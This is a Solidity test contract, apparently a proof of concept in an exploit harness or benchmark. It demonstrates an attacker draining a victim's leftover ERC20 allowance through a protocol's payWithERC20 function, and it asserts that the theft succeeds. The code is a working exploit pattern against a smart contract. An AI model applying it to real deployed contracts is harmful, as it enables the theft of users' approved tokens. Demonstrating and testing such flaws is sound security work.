// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9104_L05_r2 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_extra_approval", 1);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Admin configures payment token and update cost (normal setup)
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim (worker) funds and approves protocol for update-cost payment
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), 1000e18);

        // Victim tops up 100 tokens (normal use), leaving 900 residual allowance
        vm.prank(VICTIM);
        blueprint.userTopUp(address(mockToken), 100e18);

        uint256 victimBefore = mockToken.balanceOf(VICTIM);

        // Attacker front-runs the worker's next approve by draining residual allowance
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 900e18, VICTIM, ATTACKER);

        assertEq(mockToken.balanceOf(ATTACKER), 900e18, "attacker did not drain allowance");
        assertLt(mockToken.balanceOf(VICTIM), victimBefore, "victim not drained");
    }
}
